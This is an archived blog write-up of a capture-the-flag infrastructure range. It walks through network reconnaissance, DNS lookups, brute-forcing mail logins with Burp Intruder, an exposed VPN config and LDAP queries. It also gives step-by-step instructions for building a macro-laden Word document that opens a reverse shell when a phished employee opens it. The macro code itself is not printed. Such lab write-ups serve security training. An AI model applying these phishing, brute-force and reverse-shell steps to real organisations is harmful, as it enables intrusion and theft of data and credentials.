# Are you ready to take over entire infrastructure?

- **Source URL:** https://medium.com/@nebty/are-you-ready-to-take-over-entire-infrastructure-a93d2a0f902c?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251029030432/https://medium.com/@nebty/are-you-ready-to-take-over-entire-infrastructure-a93d2a0f902c
- **Fetched:** 2026-12-24
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7462 (id 7462)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Are you ready to take over entire infrastructure? The Complete Guide to Hacking. **Standoff365 \[Infra 1–6\]**

Hi there! Have you ever wondered how a cyber-attack starts and how it ends? How you can turn simple network reconnaissance into full control of an infrastructure? Welcome to this series of articles where I’ll walk you through my experience with a simulated corporate takeover. We’ll cover everything — from reconnaissance to hacking mail servers and infiltrating internal systems via VPN. The best part? I’ll not only share the solutions but also give you insights into my thought process along the way. This isn’t just a tutorial; it’s a behind-the-scenes look at the art of hacking.

Today, we begin with the first part — from reconnaissance to gaining access to internal mail. If you enjoy this journey, there’s much more to come. Ready to dive in? Let’s get started!

If you want to try it out with me, the [link](https://range.standoff365.com/en-US/battle/7/risk/440/) is to CTF.

Disclaimer: This article is intended solely for educational purposes in the field of information security. The author encourages readers to use the knowledge gained ethically and strictly within the law, only to protect and enhance information security. Any misuse of the information presented is unacceptable and may be prosecuted.

### 1. Before the Attack (Reconnaissance)

Like any good operation, before launching an attack, you need to gather intel. Our target subnet is \`10.124.1.224/27\`, so I started with an Nmap scan:


nmap -sP 10.124.1.224/27

The scan results showed several active hosts:


Starting Nmap 7.94SVN ( https://nmap.org ) at 2024–08–25 12:49 EDT

Nmap scan report for aircraft.edu.stf (10.124.1.231)

Host is up (0.0053s latency).

…

Nmap done: 32 IP addresses (13 hosts up) scanned in 1.31 seconds

Based on these results, I created a file for \`/etc/hosts\`:


10.124.1.231 aircraft.edu.stf

10.124.1.232 calculator.edu.stf

10.124.1.233 library.edu.stf

10.124.1.234 wp.edu.stf

10.124.1.235 www.edu.stf

10.124.1.236 gallery.edu.stf

10.124.1.237 utils.edu.stf

10.124.1.238 shop.edu.stf

10.124.1.239 tokenizer.edu.stf

10.124.1.240 bind.edu.stf

10.124.1.241 smashmusic.edu.stf

10.124.1.242 test-webserver.edu.stf

10.124.1.253 vpn.edu.stf

This info will come in handy later when analyzing the infrastructure. After this, I investigated the functionality of each website.

### 2. \[infra-1\]Foreign Intelligence

`Task: Find the company’s user accounts from external web resources.`
This might seem straightforward, but it still required some digging through different pages. Eventually, I found three emails at the bottom of one website([http://10.124.1.235/](http://10.124.1.235/)), and one of them fit the flag criteria.

### 3. \[infra-2\]Gaining access to internal mail

Now the real fun begins — passwords! Here’s the list I used:


password

anna

dancer

qwerty

12345678

omgpop

peanut

alexander

summer

ricardo

After analyzing the websites, I found a couple of login pages. I tried brute-forcing them with this password list, but it didn’t work. Like many others, I initially thought this was the correct approach, but it turned out to be a dead end.

This led me to rethink my strategy. I scanned some ports but found nothing useful. Even trying to find subdomains like \`mail.\*\*\*\` didn’t help.

The correct approach was using utilities like \`dig\` and \`nslookup\` to locate the DNS server on port 53. Key takeaway: always scan the network to find the IP address of the machine handling DNS.

```
nslookup mail.edu.stf 10.124.1.240
Server: 10.124.1.240
Address: 10.124.1.240#53
Name: mail.edu.stf
Address: 10.124.1.203
```
or

```
dig @10.124.1.240 edu.stf MX
; <<>> DiG 9.19.21-1-Debian <<>> @10.124.1.240 edu.stf MX
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 5611
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 2
;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 1232
; COOKIE: bc927840ec24cc790100000066d2c36b7d655ed7353a1ba8 (good)
;; QUESTION SECTION:
;edu.stf. IN MX
;; ANSWER SECTION:
edu.stf. 604800 IN MX 10 mail.edu.stf.
;; ADDITIONAL SECTION:
mail.edu.stf. 604800 IN A 10.124.1.203
;; Query time: 4 msec
;; SERVER: 10.124.1.240#53(10.124.1.240) (UDP)
;; WHEN: Sat Aug 31 03:17:01 EDT 2024
;; MSG SIZE rcvd: 101
```
Once I had the server, I connected via HTTPS and intercepted the request using Burp Suite. In the “Intruder” tab, I switched the attack type to “Cluster Bomb” and set two payloads: one for usernames and one for passwords.

**Important Note:** Record the found passwords, as they might be useful in later tasks.

After bruteforcing, we find the login credentials:

```
s_dotson@edu.stf : ricardo
r_andrews@edu.stf : dancer
```
The goal was to send an email to:


getmailflag@edu.stf

If the email had already been sent, you just needed to retrieve the flag.

### 4. \[infra-3\] Gaining access to the company’s VPN

I initially thought I’d need to focus on scanning the domain \`vpn.edu.stf\`, but that didn’t turn up anything. Judging by the number of people who had solved this challenge, I realized the solution must be simple.

I went back to the \`www\` domain and found an interesting directory using a scanner: \`/config\`. Inside, there was the VPN configuration file:


# vpn access flag

# <HereFlag>

client

dev tun

proto tcp


...
And just like that, we had the flag and the VPN access configuration.

### 5. \[infra-4\] Internal Intelligence (Active Directory)

The next task was to find the phone number of Gerard Rodriguez. To do this, I needed to set up a second VPN. I copied the configuration file from the previous task and created a new VPN file, like so:


sudo nano standoff_<name>_Infra.ovpn

After connecting, I logged in using:


r_andrews : dancer

From the vpn logs we extract the necessary dns controller 10.154.16.134.

vpn logs:

`2024–08–31 11:00:03 us=378966 PUSH: Received control message: ‘PUSH_REPLY,dhcp-option DNS 10.154.16.134,route 10.154.16.0 255.255.254.0,route-gateway 10.154.17.1,topology subnet,ping 10,ping-restart 120,ifconfig 10.154.17.5 255.255.255.224,peer-id 0,cipher AES-256-GCM’`
Next, I scanned the DNS controller using \`nmap\`:


nmap -Pn 10.154.16.134

Several key ports were open, including 53 (DNS), 88 (Kerberos), and 389 (LDAP). From there, I used \`ldapsearch\` to pull user information:


ldapsearch -x -H ldap://10.154.16.134 -D “CN=Ralf Andrews,CN=Users,DC=edu,DC=stf” -W -b “CN=g_rodriquez,OU=Operators department,OU=Departments,DC=edu,DC=stf” “(objectClass=*)” telephoneNumber mobile pager

And here it is — Gerard’s phone number: \<number>. Another flag down!

### 6. \[infra-5\] Gaining access to a human resources employee’s computer

Next, I needed to gain access to HR employee S. Dotson’s computer. For this, I used a macro-based reverse shell, generated with a Python [script](https://github.com/glowbase/macro_reverse_shell).


python generate.py <LHOST> <LPORT>

output example:

This [article](/@fdlmhrm/navigating-the-risk-of-reverse-shell-through-microsoft-macros-8a553b490051) describes an example of creating macros in Word

Let’s break this down step by step:

1. Create and Save the Document:
— First, you need to create a new Word document. It’s important to save the document in an older format, specifically “Word 97–2003 Document”. To do this:
— Open Microsoft Word.
— Create a new blank document.
— Go to “File > Save As”.
— In the “Save as type” dropdown, choose “Word 97–2003 Document (\*.doc)”.
— Name your document and save it. The file extension should be \`.doc\`, not \`.docx\`.

2\. Open the Macros Menu:

— After saving the document, you need to enable and create a macro inside the file:

— At the top of Word, go to the “View” tab on the ribbon.

— Look for the “Macros” button on the right side of the toolbar and click on it.

— In the dropdown menu, select “View Macros”.

3\. Choose the Macro Target:

— In the Macros window, you’ll see a list of available macros. Here, you need to specify where you want to create your macro:

— In the “Macros in” dropdown, select “\<Filename> document”, where \`\<Filename>\` is the name of the document you just saved. This ensures that the macro will be stored in your current file.

4\. Create the Macro:

— After selecting the target document, click “Create”.

— A new window will open, showing the VBA (Visual Basic for Applications) editor. This is where you can write or paste your macro code.

5\. Replace Macro with Reverse Shell Code:

— Now, take the output from your “Macro Reverse Shell” script. 

— Go back to the VBA editor window and replace any default content there with the reverse shell macro code.

6\. Save the Macro-Enabled Document:

— After pasting the reverse shell macro code, close the VBA editor window.

— Save the document again (it’s still in the \`.doc\` format). This file is now embedded with the malicious macro.

And that’s it! Your document is now ready to be used as a phishing attack vector. When someone opens the document and enables macros, the reverse shell will execute, giving you access to the target system.

And after logged in via OWA using the following credentials:


r_andrews : dancer

After sending the infected document to \`s\_dotson@edu.stf\`.

I waited for them to open the file and gained access.

**Note: Our bots sometimes act so slow you’d think they were on vacation. Don’t be surprised if they don’t always open emails — they seem to have a life of their own!**

```
`rlwrap` (readline wrapper) adds to commands that do not support this:
1.Command line editing (arrow navigation, Ctrl+A, Ctrl+E, etc.)
2.Command history (up/down arrow access)
3.Auto-complete (Tab)
4.Improved handling of multiline input
This makes working with utilities like nc (netcat) more convenient, especially for long sessions or debugging.
```
From there, I ran a PowerShell command to find the target file:


Get-ChildItem -Path C:\ -Recurse -Filter hr.txt

Open it up and get the flag.

### 7. \[infra-6\] Gaining access to a human resources employee’s computer

This step was almost identical to the previous one. I sent the macro-infected document to T. Mathis (\`t\_mathis@edu.stf\`), and once again gained access to the system. After following the same process, I retrieved the final flag.

## Conclusion

And that’s the first step toward taking over a company’s infrastructure. I started with simple network scanning and ended up with full access to internal email and HR computers. But this is just the beginning! There’s still plenty more to come — deeper Active Directory reconnaissance, VPN exploitation, access to critical data, and maybe even complete control over the system.

If this article gets enough attention, I’ll happily release the next chapter. Keep an eye out for the next part, and get ready for even more hacking challenges!

**Join my channel where the worlds of InfoSec, pentesting, and Bug Bounty come together!** 🌐

On this channel, you’ll discover:

- Essential resources to master cybersecurity.
- Techniques, notes, and tips for vulnerability hunting.
- Exciting quests with valuable rewards and challenges.
- The latest trends and news in cybersecurity.

Level up your skills and dive into the InfoSec world with me!

**Join here:** [t.me/the\_hacker\_saga](https://t.me/the_hacker_saga)

Author: Nebty

Сo-author: Archivist
